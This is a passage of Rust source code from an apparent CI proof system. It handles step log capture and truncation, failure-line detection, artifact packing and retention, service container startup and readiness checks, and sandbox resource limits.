        while !text.is_char_boundary(a) {
            a -= 1;
        }
        while !text.is_char_boundary(b) {
            b += 1;
        }
        text = format!("{}\n…\n{}", &text[..a], &text[b..]);
    }
    let mut log = capture.end();
    if exit == CANCELLED {
        log.lines.push((start.elapsed().as_millis() as u64, "cancelled: the task's files changed, a newer tree is being proven".into()));
    }
    if let Some(hit) = hit {
        log.lines.push((start.elapsed().as_millis() as u64, format!("sandbox: {hit}")));
    }
    (Step { name: String::new(), command: command.to_string(), exit, seconds: start.elapsed().as_secs_f64(), output: text }, log)
}

/// How much of a step's output its log keeps: the first megabyte and the last three, the lines
/// between counted. A line longer than `LINE_MAX` (a minified bundle printed whole) is cut there.
const LOG_HEAD: usize = 1 << 20;
const LOG_TAIL: usize = 3 << 20;
const LINE_MAX: usize = 64 << 10;

/// A step's whole output as a CI keeps it: each line with when it came.
#[derive(Clone, Debug, Default, serde::Serialize, Deserialize)]
pub struct Log {
    /// When the step started, in milliseconds since the epoch.
    pub started: i64,
    /// Each line, with the milliseconds since the start when it came, as a terminal shows it: a
    /// progress bar drawn again with `\r` as its last state.
    pub lines: Vec<(u64, String)>,
    /// The lines left out when there were more than `LOG_HEAD` and `LOG_TAIL` keep.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub cut: Option<Cut>,
}

/// What a log leaves out: `lines` lines, `bytes` bytes, between `lines[at - 1]` and `lines[at]`.
#[derive(Clone, Copy, Debug, serde::Serialize, Deserialize)]
pub struct Cut {
    pub at: usize,
    pub lines: usize,
    pub bytes: u64,
}

/// A log as it is written: the head while it holds less than `LOG_HEAD`, then the tail, whose
/// oldest lines go once it holds more than `LOG_TAIL`.
struct Capture {
    start: Instant,
    log: Log,
    pending: Vec<u8>,
    head: usize,
    tail: std::collections::VecDeque<(u64, String)>,
    tail_bytes: usize,
    cut_lines: usize,
    cut_bytes: u64,
}

impl Capture {
    fn new(start: Instant) -> Capture {
        Capture { start, log: Log { started: now_ms(), ..Default::default() }, pending: Vec::new(), head: 0, tail: Default::default(), tail_bytes: 0, cut_lines: 0, cut_bytes: 0 }
    }

    /// What the step wrote since: each line that ended, masked, and the rest once it is over.
    fn feed(&mut self, bytes: &[u8], end: bool, hidden: &[String]) {
        self.pending.extend_from_slice(bytes);
        let mut done = 0;
        while let Some(n) = self.pending[done..].iter().position(|b| *b == b'\n') {
            let line = self.pending[done..done + n].to_vec();
            self.line(&line, hidden);
            done += n + 1;
        }
        self.pending.drain(..done);
        if (end && !self.pending.is_empty()) || self.pending.len() > LINE_MAX {
            let line = std::mem::take(&mut self.pending);
            self.line(&line[..line.len().min(LINE_MAX)], hidden);
        }
    }

    fn line(&mut self, bytes: &[u8], hidden: &[String]) {
        let bytes = bytes.strip_suffix(b"\r").unwrap_or(bytes);
        let shown = bytes.rsplit(|b| *b == b'\r').next().unwrap_or(bytes);
        let line = mask(&String::from_utf8_lossy(shown), hidden);
        let ms = self.start.elapsed().as_millis() as u64;
        if self.head < LOG_HEAD {
            self.head += line.len() + 1;
            self.log.lines.push((ms, line));
            return;
        }
        self.tail_bytes += line.len() + 1;
        self.tail.push_back((ms, line));
        while self.tail_bytes > LOG_TAIL {
            let Some((_, old)) = self.tail.pop_front() else { break };
            self.tail_bytes -= old.len() + 1;
            self.cut_lines += 1;
            self.cut_bytes += old.len() as u64 + 1;
        }
    }

    fn end(mut self) -> Log {
        if self.cut_lines > 0 {
            self.log.cut = Some(Cut { at: self.log.lines.len(), lines: self.cut_lines, bytes: self.cut_bytes });
        }
        self.log.lines.extend(self.tail);
        self.log
    }
}

/// The line of a log where a red step first says what failed: a compiler's `error`, a runner's
/// FAIL, `×` or `✗`, a panic, a traceback. None: nothing says so, the end is what to read.
pub fn first_failure<'a>(lines: impl IntoIterator<Item = &'a str>) -> Option<usize> {
    static FAILED: std::sync::OnceLock<Regex> = std::sync::OnceLock::new();
    let failed = FAILED.get_or_init(|| {
        Regex::new(r"^error(\[E\d+\])?:|: error TS\d+|\berror TS\d+:|\bFAIL(ED)?\b|^\s*(×|✗|✕|●) |panicked at|^Traceback \(most recent call last\)|^(\w+)?(Error|Exception): |^npm ERR!|\bERR_PNPM_|^\s*--- FAIL:|\*\*\* \[.*\] Error \d+").unwrap()
    });
    let colors = Regex::new(r"\x1b\[[0-9;?]*[A-Za-z]").unwrap();
    lines.into_iter().position(|l| failed.is_match(&colors.replace_all(l, "")))
}

/// The lines of a log worth reading first, as indexes `[from, to)`: `n` lines from a few before
/// the first failure, or its last `n` when none is found.
pub fn around_failure(log: &Log, n: usize) -> (usize, usize) {
    let total = log.lines.len();
    match first_failure(log.lines.iter().map(|(_, l)| l.as_str())) {
        Some(i) => {
            let from = i.saturating_sub(n / 6);
            (from, (from + n).min(total))
        }
        None => (total.saturating_sub(n), total),
    }
}

/// What a proof keeps of a step beside its output, for 14 days: its whole log, and the files its
/// `artifacts` name, packed (`.tar.gz`). Under `<data>/kept/<key>/` on the machine that proves it,
/// until a worker sends them back with its result; on the server, read by `avp proof` and AVP Live.
pub struct Kept {
    dir: PathBuf,
}

/// What one step left in the store, as a worker sends it back.
#[derive(Clone, Debug, Default, serde::Serialize, Deserialize)]
pub struct KeptStep {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub log: Option<Log>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub artifacts: Option<Artifacts>,
    /// The pack, base64.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub pack: Option<String>,
    /// What each test read, when the step's runner wrote it into AVP_READS: the verdict registry
    /// takes it once the proof is back.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reads: Option<crate::registry::StepReads>,
}

/// What a step's pack holds, and what it could not.
#[derive(Clone, Debug, Default, serde::Serialize, Deserialize)]
pub struct Artifacts {
    pub files: usize,
    /// The files' bytes, and the pack's.
    pub bytes: u64,
    pub packed: u64,
    /// Paths it names that the step did not make.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub missing: Vec<String>,
    /// Files past the proof's cap (`ARTIFACTS_MAX`), or that are not plain files (a link).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub left_out: Vec<String>,
    /// Why nothing could be packed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub error: Option<String>,
}

/// How long a proof's logs and artifacts are kept.
const KEPT_FOR: Duration = Duration::from_secs(14 * 86_400);
/// The bytes of artifacts one proof keeps (one job of a split proof, one shard of the whole suite).
pub const ARTIFACTS_MAX: u64 = 100 << 20;

/// The name a step's log and artifacts are kept under: what the step says of itself. No field of a
/// proof names them, so they reach it by whatever way its steps go (a worker's result, a shard run
/// again, a revert's proof), and a proof from before simply has none. The seconds count to the
/// millisecond: a float read back from JSON may differ in its last bit.
pub fn kept_key(step: &Step) -> String {
    let mut h = blake3::Hasher::new();
    h.update(format!("{}\0{}\0{}\0", step.command, step.exit, (step.seconds * 1000.0).round() as i64).as_bytes());
    h.update(step.output.as_bytes());
    h.finalize().to_hex()[..32].to_string()
}

impl Kept {
    pub fn new(data: &Path) -> Kept {
        Kept { dir: data.join("kept") }
    }

    fn entry(&self, key: &str) -> Option<PathBuf> {
        (key.len() == 32 && key.bytes().all(|b| b.is_ascii_hexdigit())).then(|| self.dir.join(key))
    }

    /// Keeps a step's log and artifacts (a pack written as `artifacts.tar.gz` in `pack_from`'s
    /// place), then lets go of what is older than 14 days.
    pub fn put(&self, key: &str, step: &KeptStep, pack_from: Option<&Path>) -> Result<()> {
        let dir = self.entry(key).context("not a step's key")?;
        fs::create_dir_all(&dir)?;
        if let Some(log) = &step.log {
            fs::write(dir.join("log.json"), serde_json::to_vec(log)?)?;
            // How many lines it says, read for every proof shown without reading the log.
            fs::write(dir.join("log.lines"), (log.lines.len() + log.cut.map_or(0, |c| c.lines)).to_string())?;
        }
        if let Some(a) = &step.artifacts {
            fs::write(dir.join("artifacts.json"), serde_json::to_vec(a)?)?;
        }
        if let Some(r) = &step.reads {
            fs::write(dir.join("reads.json"), serde_json::to_vec(r)?)?;
        }
        if let Some(from) = pack_from {
            fs::rename(from, dir.join("artifacts.tar.gz"))?;
        } else if let Some(b64) = &step.pack {
            use base64::Engine as _;
            fs::write(dir.join("artifacts.tar.gz"), base64::engine::general_purpose::STANDARD.decode(b64)?)?;
        }
        self.sweep();
        Ok(())
    }

    pub fn log(&self, key: &str) -> Option<Log> {
        serde_json::from_slice(&fs::read(self.entry(key)?.join("log.json")).ok()?).ok()
    }

    /// The lines the step printed, when its log is kept.
    pub fn lines(&self, key: &str) -> Option<usize> {
        fs::read_to_string(self.entry(key)?.join("log.lines")).ok()?.trim().parse().ok()
    }

    pub fn artifacts(&self, key: &str) -> Option<Artifacts> {
        serde_json::from_slice(&fs::read(self.entry(key)?.join("artifacts.json")).ok()?).ok()
    }

    /// What the step's runner said each test read, taken out of the store: the registry keeps it.
    pub fn take_reads(&self, key: &str) -> Option<crate::registry::StepReads> {
        let path = self.entry(key)?.join("reads.json");
        let reads = serde_json::from_slice(&fs::read(&path).ok()?).ok();
        let _ = fs::remove_file(path);
        reads
    }

    /// The step's pack, when it has one.
    pub fn pack(&self, key: &str) -> Option<PathBuf> {
        Some(self.entry(key)?.join("artifacts.tar.gz")).filter(|p| p.is_file())
    }

    /// What a worker sends back of a step, taken out of its own store.
    pub fn take(&self, key: &str) -> Option<KeptStep> {
        use base64::Engine as _;
        let dir = self.entry(key)?;
        let reads = fs::read(dir.join("reads.json")).ok().and_then(|b| serde_json::from_slice(&b).ok());
        let step = KeptStep { log: self.log(key), artifacts: self.artifacts(key), pack: fs::read(dir.join("artifacts.tar.gz")).ok().map(|b| base64::engine::general_purpose::STANDARD.encode(b)), reads };
        let _ = fs::remove_dir_all(&dir);
        (step.log.is_some() || step.artifacts.is_some() || step.reads.is_some()).then_some(step)
    }

    /// A step a task's proof ran as several jobs, shown as one: its log is its shares' one after the
    /// other, its pack theirs, each in a folder of its own (`share-1-3/`).
    pub fn merge(&self, merged: &Step, shares: &[(&str, &Step)]) {
        let mut log = Log { started: i64::MAX, ..Default::default() };
        let (mut packs, mut artifacts) = (Vec::new(), Artifacts::default());
        for (shard, st) in shares {
            let key = kept_key(st);
            if let Some(l) = self.log(&key) {
                log.started = log.started.min(l.started);
                log.lines.push((0, format!("== share {shard}, exit {}", st.exit)));
                log.lines.extend(l.lines);
            }
            if let (Some(a), Some(p)) = (self.artifacts(&key), self.pack(&key)) {
                artifacts.files += a.files;
                artifacts.bytes += a.bytes;
                artifacts.missing.extend(a.missing);
                artifacts.left_out.extend(a.left_out);
                packs.push((format!("share-{}", shard.replace('/', "-")), p));
            }
        }
        if log.lines.is_empty() {
            return;
        }
        let key = kept_key(merged);
        let mut step = KeptStep { log: Some(log), ..Default::default() };
        let mut packed = None;
        if !packs.is_empty() {
            let tmp = self.dir.join(format!("merge-{}", ulid::Ulid::new()));
            let out = tmp.with_extension("tar.gz");
            let unpacked = packs.iter().all(|(sub, p)| fs::create_dir_all(tmp.join(sub)).is_ok() && Command::new("tar").arg("-xzf").arg(p).arg("-C").arg(tmp.join(sub)).status().is_ok_and(|s| s.success()));
            if unpacked && Command::new("tar").arg("-czf").arg(&out).arg("-C").arg(&tmp).arg(".").status().is_ok_and(|s| s.success()) {
                artifacts.packed = fs::metadata(&out).map(|m| m.len()).unwrap_or(0);
                packed = Some(out);
            }
            let _ = remove_all(&tmp);
            step.artifacts = Some(artifacts);
        }
        if let Err(e) = self.put(&key, &step, packed.as_deref()) {
            eprintln!("the log of a split step not kept: {e:#}");
        }
    }

    /// Lets go of what was kept more than 14 days ago, at most once an hour.
    fn sweep(&self) {
        static LAST: std::sync::atomic::AtomicI64 = std::sync::atomic::AtomicI64::new(0);
        let now = now_ms();
        if now - LAST.load(Ordering::Relaxed) < 3_600_000 {
            return;
        }
        LAST.store(now, Ordering::Relaxed);
        for e in fs::read_dir(&self.dir).into_iter().flatten().flatten() {
            let Ok(meta) = e.metadata() else { continue };
            if meta.modified().is_ok_and(|t| t.elapsed().is_ok_and(|age| age > KEPT_FOR)) {
                // A step's folder, or a pack a stop left halfway.
                let _ = if meta.is_dir() { remove_all(&e.path()) } else { fs::remove_file(e.path()).map_err(Into::into) };
            }
        }
    }
}

/// Packs what `paths` name in the step's folder `dir` (a folder: what is under it) into `out`, at
/// most `budget` bytes of files, what is past it listed as left out. Plain files only, found without
/// following a link: nothing outside the folder is ever packed. By the machine's `tar`.
fn pack(dir: &Path, paths: &[String], budget: &mut u64, out: &Path) -> Artifacts {
    let mut a = Artifacts::default();
    let (mut files, mut seen, mut over) = (Vec::new(), BTreeSet::new(), 0);
    let Ok(root) = dir.canonicalize() else { return Artifacts { error: Some("the step's folder is gone".into()), ..a } };
    for p in paths {
        let rel = p.trim_end_matches('/');
        match dir.join(rel).canonicalize() {
            Err(_) => a.missing.push(p.clone()),
            // A path through a link (`out/` pointing at /tmp) would leave the folder.
            Ok(c) if !safe_path(rel) || !c.starts_with(&root) => a.left_out.push(p.clone()),
            Ok(_) => {}
        }
        if a.missing.contains(p) || a.left_out.contains(p) {
            continue;
        }
        let mut todo = vec![PathBuf::from(rel)];
        while let Some(rel) = todo.pop() {
            let Ok(meta) = fs::symlink_metadata(dir.join(&rel)) else { continue };
            let name = rel.to_string_lossy().to_string();
            if meta.is_dir() {
                let mut inner: Vec<PathBuf> = fs::read_dir(dir.join(&rel)).into_iter().flatten().flatten().map(|e| rel.join(e.file_name())).collect();
                inner.sort_by(|x, y| y.cmp(x));
                todo.extend(inner);
            } else if !seen.insert(name.clone()) {
                continue;
            } else if !meta.is_file() || name.chars().any(|c| c.is_control() || c == '\\') || meta.len() > *budget {
                // A link, a socket, a name `tar -T` would read as another, or past the cap.
                if a.left_out.len() < 50 { a.left_out.push(name) } else { over += 1 }
            } else {
                *budget -= meta.len();
                a.bytes += meta.len();
                files.push(name);
            }
        }
    }
    if over > 0 {
        a.left_out.push(format!("… {over} more"));
    }
    a.files = files.len();
    if files.is_empty() {
        return a;
    }
    // `./` before each name: one starting with `-` must not read as an option.
    let list = out.with_extension("list");
    let packed = fs::write(&list, files.iter().map(|f| format!("./{f}\n")).collect::<String>()).map_err(|e| e.to_string()).and_then(|_| {
        let o = Command::new("tar").arg("-czf").arg(out).arg("-C").arg(dir).arg("-T").arg(&list).stdin(Stdio::null()).output().map_err(|e| format!("tar: {e}"))?;
        if o.status.success() { Ok(()) } else { Err(format!("tar: {}", String::from_utf8_lossy(&o.stderr).trim())) }
    });
    let _ = fs::remove_file(&list);
    match packed {
        Ok(()) => a.packed = fs::metadata(out).map(|m| m.len()).unwrap_or(0),
        Err(e) => {
            let _ = fs::remove_file(out);
            a = Artifacts { files: 0, bytes: 0, error: Some(e), ..a };
        }
    }
    a
}

/// `step=<name>` for a proof's log and artifacts routes, the name percent-encoded.
pub fn step_query(name: &str) -> String {
    let enc: String = name.bytes().map(|b| if b.is_ascii_alphanumeric() || b"-_.~".contains(&b) { (b as char).to_string() } else { format!("%{b:02X}") }).collect();
    format!("step={enc}")
}

/// Ports given to the services of the checks this process runs, until they stop: two checks at once
/// never get the same one, even freed by the OS between its pick and the service's bind.
static PORTS: Mutex<BTreeSet<u16>> = Mutex::new(BTreeSet::new());

/// `n` free ports of 127.0.0.1, none another check of this process holds.
fn free_ports(n: usize) -> std::io::Result<Vec<u16>> {
    let mut held = PORTS.lock().unwrap_or_else(|e| e.into_inner());
    // Every listener open until all are picked: the OS hands out n different ports.
    let mut open = Vec::new();
    let mut out = Vec::new();
    while out.len() < n {
        let l = std::net::TcpListener::bind("127.0.0.1:0")?;
        let port = l.local_addr()?.port();
        if held.insert(port) {
            out.push(port);
        }
        open.push(l);
    }
    Ok(out)
}

/// Whether something answers on 127.0.0.1:`port`: it accepts the connection and does not close it
/// at once. Docker's proxy accepts on a container's port before the service inside listens, then
/// hangs up.
fn answers(port: u16) -> bool {
    let Ok(mut s) = std::net::TcpStream::connect_timeout(&([127, 0, 0, 1], port).into(), Duration::from_secs(1)) else { return false };
    let _ = s.set_read_timeout(Some(Duration::from_millis(300)));
    match std::io::Read::read(&mut s, &mut [0u8; 1]) {
        Ok(n) => n > 0,
        Err(e) => matches!(e.kind(), std::io::ErrorKind::WouldBlock | std::io::ErrorKind::TimedOut),
    }
}

/// Whether `cmd` exits 0 within `within`; past it, it is stopped, with what it started.
fn succeeds(cmd: &mut Command, within: Duration) -> bool {
    let Ok(mut child) = cmd.stdin(Stdio::null()).stdout(Stdio::null()).stderr(Stdio::null()).spawn() else { return false };
    let deadline = Instant::now() + within;
    loop {
        match child.try_wait() {
            Ok(Some(status)) => return status.success(),
            Ok(None) if Instant::now() < deadline => std::thread::sleep(Duration::from_millis(20)),
            _ => {
                stop(&mut child, Duration::ZERO);
                return false;
            }
        }
    }
}

/// Stops a process AVP started in a group of its own, and what it started: asked first, killed
/// after `grace`.
fn stop(child: &mut std::process::Child, grace: Duration) {
    #[cfg(unix)]
    unsafe {
        libc::kill(-(child.id() as i32), libc::SIGTERM);
    }
    let deadline = Instant::now() + grace;
    while Instant::now() < deadline && matches!(child.try_wait(), Ok(None)) {
        std::thread::sleep(Duration::from_millis(50));
    }
    #[cfg(unix)]
    unsafe {
        libc::kill(-(child.id() as i32), libc::SIGKILL);
    }
    let _ = child.kill();
    let _ = child.wait();
}

/// docker, or podman where docker is not: whichever this machine has.
fn container_tool() -> Option<&'static str> {
    static TOOL: std::sync::OnceLock<Option<&'static str>> = std::sync::OnceLock::new();
    *TOOL.get_or_init(|| ["docker", "podman"].into_iter().find(|t| Command::new(t).arg("--version").stdout(Stdio::null()).stderr(Stdio::null()).status().is_ok_and(|s| s.success())))
}

/// `{port}`, `{port:<inner port>}` and `{data}` of a service filled in.
fn fill(text: &str, ports: &[(u16, u16)], data: Option<&Path>) -> String {
    let mut text = text.to_string();
    for (inner, host) in ports {
        text = text.replace(&format!("{{port:{inner}}}"), &host.to_string());
    }
    if let Some((_, host)) = ports.first() {
        text = text.replace("{port}", &host.to_string());
    }
    match data {
        Some(d) => text.replace("{data}", &d.to_string_lossy()),
        None => text,
    }
}

/// The last lines of what a service printed, why it never was ready: the reason before them stays
/// in the 25 lines `avp check` shows of a red step.
fn tail(text: &str) -> String {
    let lines: Vec<&str> = text.lines().collect();
    lines[lines.len().saturating_sub(20)..].join("\n")
}

enum Running {
    /// docker or podman, and the container's name.
    Container(&'static str, String),
    Process(std::process::Child),
}

/// One service started: what it is, how it is reached.
struct Started<'a> {
    service: &'a Service,
    /// (its port, the machine's port): a container's ports, or ({port}, {port}) for a command.
    ports: Vec<(u16, u16)>,
    env: Vec<(OsString, OsString)>,
    log: PathBuf,
}

/// The services of one check, up. Dropped, whatever ended the check (red, a cancel, an error, a
/// panic), they are stopped and removed, with their data.
struct Up {
    running: Vec<Running>,
    ports: Vec<u16>,
    folder: PathBuf,
    /// What every step gets of them: each one's `env`, its ports filled in.
    env: Vec<(OsString, OsString)>,
}

impl Drop for Up {
    fn drop(&mut self) {
        for r in &mut self.running {
            match r {
                Running::Container(tool, name) => {
                    let _ = Command::new(*tool).args(["rm", "-f", "-v", name.as_str()]).stdout(Stdio::null()).stderr(Stdio::null()).status();
                }
                Running::Process(child) => stop(child, Duration::from_secs(5)),
            }
        }
        let mut held = PORTS.lock().unwrap_or_else(|e| e.into_inner());
        for p in &self.ports {
            held.remove(p);
        }
        let _ = remove_all(&self.folder);
    }
}

impl Up {
    /// Starts `services` for the candidate laid out in `dir`, their data and logs in `folder`, all
    /// at once, and waits until each is ready. Err: the step that says which one never was, and why.
    /// In a sandbox, they live in the job's network (`Jail::service_args`): each on its own port.
    fn start(services: &[&Service], dir: &Path, folder: &Path, env: &[(OsString, OsString)], cancel: &AtomicBool, jail: Option<&Jail>) -> std::result::Result<Up, Step> {
        let began = Instant::now();
        let failed = |s: &Service, exit: i32, output: String| Step {
            name: format!("service {}", s.name),
            command: match &s.kind {
                ServiceKind::Image { image, .. } => image.clone(),
                ServiceKind::Run(run) => run.clone(),
            },
            exit,
            seconds: began.elapsed().as_secs_f64(),
            output,
        };
        let mut up = Up { running: vec![], ports: vec![], folder: folder.to_path_buf(), env: vec![] };
        // What an earlier check in this slot left, cut before its end (the server stopped): emptied,
        // not removed, since a sandbox has it mounted already.
        for old in fs::read_dir(folder).into_iter().flatten().flatten() {
            let _ = remove_all(&old.path());
        }
        if let Err(e) = fs::create_dir_all(folder) {
            return Err(failed(services[0], 1, format!("the services' folder {}: {e}", folder.display())));
        }
        let wanted: usize = services.iter().map(|s| if let ServiceKind::Image { ports, .. } = &s.kind { ports.len() } else { 1 }).sum();
        let mut free = match free_ports(wanted) {
            Ok(p) => p,
            Err(e) => return Err(failed(services[0], 1, format!("no free port on this machine: {e}"))),
        };
        up.ports = free.clone();
        let tool = match jail {
            Some(j) => Some(j.tool),
            None => container_tool(),
        };
        if let Some(tool) = tool.filter(|_| services.iter().any(|s| matches!(s.kind, ServiceKind::Image { .. }))) {
            // Containers of an earlier check in this slot, cut before it could remove them.
            let label = format!("label=avp.folder={}", folder.display());
            if let Ok(out) = Command::new(tool).args(["ps", "-aq", "--filter", &label]).stderr(Stdio::null()).output() {
                for id in String::from_utf8_lossy(&out.stdout).split_whitespace() {
                    let _ = Command::new(tool).args(["rm", "-f", "-v", id]).stdout(Stdio::null()).stderr(Stdio::null()).status();
                }
            }
        }
        let mut started = Vec::new();
        for s in services {
            let (ports, data): (Vec<(u16, u16)>, Option<PathBuf>) = match &s.kind {
                ServiceKind::Image { ports, .. } if jail.is_some() => (ports.iter().map(|p| (*p, *p)).collect(), None),
                ServiceKind::Image { ports, .. } => (ports.iter().map(|p| (*p, free.remove(0))).collect(), None),
                ServiceKind::Run(_) => {
                    let port = free.remove(0);
                    (vec![(port, port)], Some(folder.join(&s.name)))
                }
            };
            let own: Vec<(OsString, OsString)> = s.env.iter().map(|(k, v)| (k.into(), fill(v, &ports, data.as_deref()).into())).collect();
            let log = folder.join(format!("{}.log", s.name));
            match &s.kind {
                ServiceKind::Image { image, .. } => {
                    let Some(tool) = tool else { return Err(failed(s, 1, format!("the service {} is a container, and this machine has neither docker nor podman: the steps did not run", s.name))) };
                    let name = format!("avp-{}-{}", s.name, ulid::Ulid::new().to_string().to_lowercase());
                    let mut args: Vec<String> = vec!["run".into(), "-d".into(), "--name".into(), name.clone(), "--label".into(), format!("avp.folder={}", folder.display())];
                    match jail {
                        Some(j) => args.extend(j.service_args()),
                        None => {
                            for (inner, host) in &ports {
                                args.extend(["-p".into(), format!("127.0.0.1:{host}:{inner}")]);
                            }
                        }
                    }
                    for (k, v) in &own {
                        args.extend(["-e".into(), format!("{}={}", k.to_string_lossy(), v.to_string_lossy())]);
                    }
                    args.push(image.clone());
                    // Pulls the image the first time: as long as it takes.
                    let out = Command::new(tool).args(&args).stdin(Stdio::null()).output();
                    up.running.push(Running::Container(tool, name));
                    match out {
                        Ok(o) if o.status.success() => {}
                        Ok(o) => return Err(failed(s, 1, format!("the service {} did not start ({tool} run {image}): the steps did not run\n{}", s.name, tail(&String::from_utf8_lossy(&o.stderr))))),
                        Err(e) => return Err(failed(s, 1, format!("the service {} did not start ({tool}: {e}): the steps did not run", s.name))),
                    }
                }
                ServiceKind::Run(run) => {
                    let data = data.as_ref().unwrap();
                    let out = fs::create_dir_all(data).and_then(|_| fs::File::create(&log)).and_then(|f| Ok((f.try_clone()?, f)));
                    let child = out.and_then(|(o, e)| shell(dir, &fill(run, &ports, Some(data)), &[env, own.as_slice()].concat(), jail).stdout(o).stderr(e).spawn());
                    match child {
                        Ok(c) => up.running.push(Running::Process(c)),
                        Err(e) => return Err(failed(s, 1, format!("the service {} did not start: {e}: the steps did not run", s.name))),
                    }
                }
            }
            up.env.extend(own.iter().cloned());
            started.push(Started { service: s, ports, env: own, log });
        }
        // All of them starting side by side, each one waited for in turn, from now: the first pull
        // of an image takes what it takes.
        let launched = Instant::now();
        // A port of the job's network is seen from inside it: the worker's own localhost is not it.
        let reached = |port: u16| match jail {
            Some(j) => j.listening(port),
            None => answers(port),
        };
        for (i, st) in started.iter().enumerate() {
            let s = st.service;
            let deadline = launched + Duration::from_secs(s.ready_s);
            let first = st.ports.first().map(|(_, host)| *host);
            let said = match &s.ready {
                Some(Ready::Command(c)) => format!("ready = `{c}`"),
                Some(Ready::Port(p)) => format!("ready = {p}"),
                None => "waiting for its port to answer".to_string(),
            };
            loop {
                if cancel.load(Ordering::Relaxed) {
                    return Err(failed(s, CANCELLED, "cancelled: the task's files changed, a newer tree is being proven".into()));
                }
                let ready = match (&s.ready, &up.running[i]) {
                    (Some(Ready::Command(c)), Running::Container(tool, name)) => succeeds(Command::new(*tool).args(["exec", name.as_str(), "sh", "-c", c.as_str()]), Duration::from_secs(10)),
                    (Some(Ready::Command(c)), Running::Process(_)) => succeeds(&mut shell(dir, &fill(c, &st.ports, Some(&up.folder.join(&s.name))), &[env, st.env.as_slice()].concat(), jail), Duration::from_secs(10)),
                    (Some(Ready::Port(p)), _) => st.ports.iter().find(|(inner, _)| inner == p).is_some_and(|(_, host)| reached(*host)),
                    (None, _) => first.is_none_or(reached),
                };
                if ready {
                    break;
                }
                // Gone before it was ready: no use waiting.
                let gone = match &mut up.running[i] {
                    Running::Process(child) => child.try_wait().ok().flatten().map(|status| (format!("exit {}", status.code().unwrap_or(-1)), fs::read_to_string(&st.log).unwrap_or_default())),
                    Running::Container(tool, name) => {
                        let running = Command::new(*tool).args(["inspect", "-f", "{{.State.Running}}", name.as_str()]).stderr(Stdio::null()).output();
                        running.ok().filter(|o| String::from_utf8_lossy(&o.stdout).trim() != "true").map(|_| ("its container stopped".to_string(), logs(tool, name)))
                    }
                };
                if let Some((how, printed)) = gone {
                    return Err(failed(s, 1, format!("the service {} stopped before it was ready ({how}): the steps did not run\n{}", s.name, tail(&printed))));
                }
                // Its `ready_s` is avp.toml's to say, the job's time the server's.
                if let Some(over) = jail.and_then(|j| j.over(&mut Instant::now())) {
                    return Err(failed(s, 1, format!("the service {} was not ready: sandbox: {over}", s.name)));
                }
                if Instant::now() >= deadline {
                    let printed = match &up.running[i] {
                        Running::Process(_) => fs::read_to_string(&st.log).unwrap_or_default(),
                        Running::Container(tool, name) => logs(tool, name),
                    };
                    return Err(failed(s, 1, format!("the service {} was not ready after {}s ({said}): the steps did not run\n{}", s.name, s.ready_s, tail(&printed))));
                }
                std::thread::sleep(Duration::from_millis(250));
            }
        }
        Ok(up)
    }
}

/// What a container printed, stdout and stderr.
fn logs(tool: &str, name: &str) -> String {
    Command::new(tool).args(["logs", "--tail", "30", name]).output().map(|o| format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr))).unwrap_or_default()
}

/// What a job may use of its worker in a sandbox. The server sends them with each job it hands over
/// (its own AVP_SANDBOX_CPUS, _MEMORY, _PIDS, _DISK, and AVP_WORKER_RUN_S, past which it gives up on
/// the job anyway); what it leaves unsaid, the worker's own variables say.
#[derive(Clone, Debug, Default, serde::Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct Limits {
    /// CPUs, as docker's `--cpus` reads them: "2", "1.5".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub cpus: Option<String>,
    /// Memory, swap included: "4g".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub memory: Option<String>,
    /// Processes and threads at once.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub pids: Option<u64>,
    /// What the job may write: its folder, and as much again in /tmp. "20g".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub disk: Option<String>,
    /// The whole job, from its slot: setup, services and steps.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub timeout_s: Option<u64>,
}

impl Limits {
    pub fn from_env() -> Limits {
        let var = |k: &str| std::env::var(k).ok().map(|v| v.trim().to_string()).filter(|v| !v.is_empty());
        Limits {
            cpus: var("AVP_SANDBOX_CPUS"),
            memory: var("AVP_SANDBOX_MEMORY"),
            pids: var("AVP_SANDBOX_PIDS").and_then(|v| v.parse().ok()),
            disk: var("AVP_SANDBOX_DISK"),
            timeout_s: Some(var("AVP_WORKER_RUN_S").and_then(|v| v.parse().ok()).unwrap_or(2400)),
        }
    }

    pub fn is_empty(&self) -> bool {
        *self == Limits::default()
    }

    /// These, what they leave unsaid taken from `other`: the server's, then the worker's.
    pub fn or(self, other: Limits) -> Limits {
        Limits { cpus: self.cpus.or(other.cpus), memory: self.memory.or(other.memory), pids: self.pids.or(other.pids), disk: self.disk.or(other.disk), timeout_s: self.timeout_s.or(other.timeout_s) }
    }
}

/// "20g", "512m", "1048576": bytes, as docker reads a size.
fn bytes(size: &str) -> Option<u64> {
    let s = size.trim().to_ascii_lowercase();
    let s = s.strip_suffix('b').unwrap_or(&s);
    let (digits, unit) = match s.find(|c: char| !c.is_ascii_digit()) {
        Some(i) => s.split_at(i),
        None => (s, ""),
    };
    let unit: u64 = match unit {
        "" => 1,
        "k" => 1 << 10,
        "m" => 1 << 20,
        "g" => 1 << 30,
        "t" => 1 << 40,
        _ => return None,
    };
    digits.parse::<u64>().ok()?.checked_mul(unit)
}

/// Why a step that failed in a sandbox may have failed: the limit it hit, by name, when its exit
/// or its output says so. The kernel says none of it in words a test runner prints.
fn limit_hit(exit: i32, output: &str, limits: &Limits) -> Option<String> {
    let named = |var: &str, value: Option<String>| value.map(|v| format!("{var}={v}")).unwrap_or_else(|| var.to_string());
    if output.contains("No space left on device") {
        Some(format!("the job ran out of disk: its limit is {} (its folder, and /tmp)", named("AVP_SANDBOX_DISK", limits.disk.clone())))
    } else if limits.pids.is_some() && ["fork: Resource temporarily unavailable", "fork: retry", "Cannot fork", "Resource temporarily unavailable (os error 11)", "pthread_create failed", "EAGAIN: resource temporarily unavailable, spawn"].iter().any(|m| output.contains(m)) {
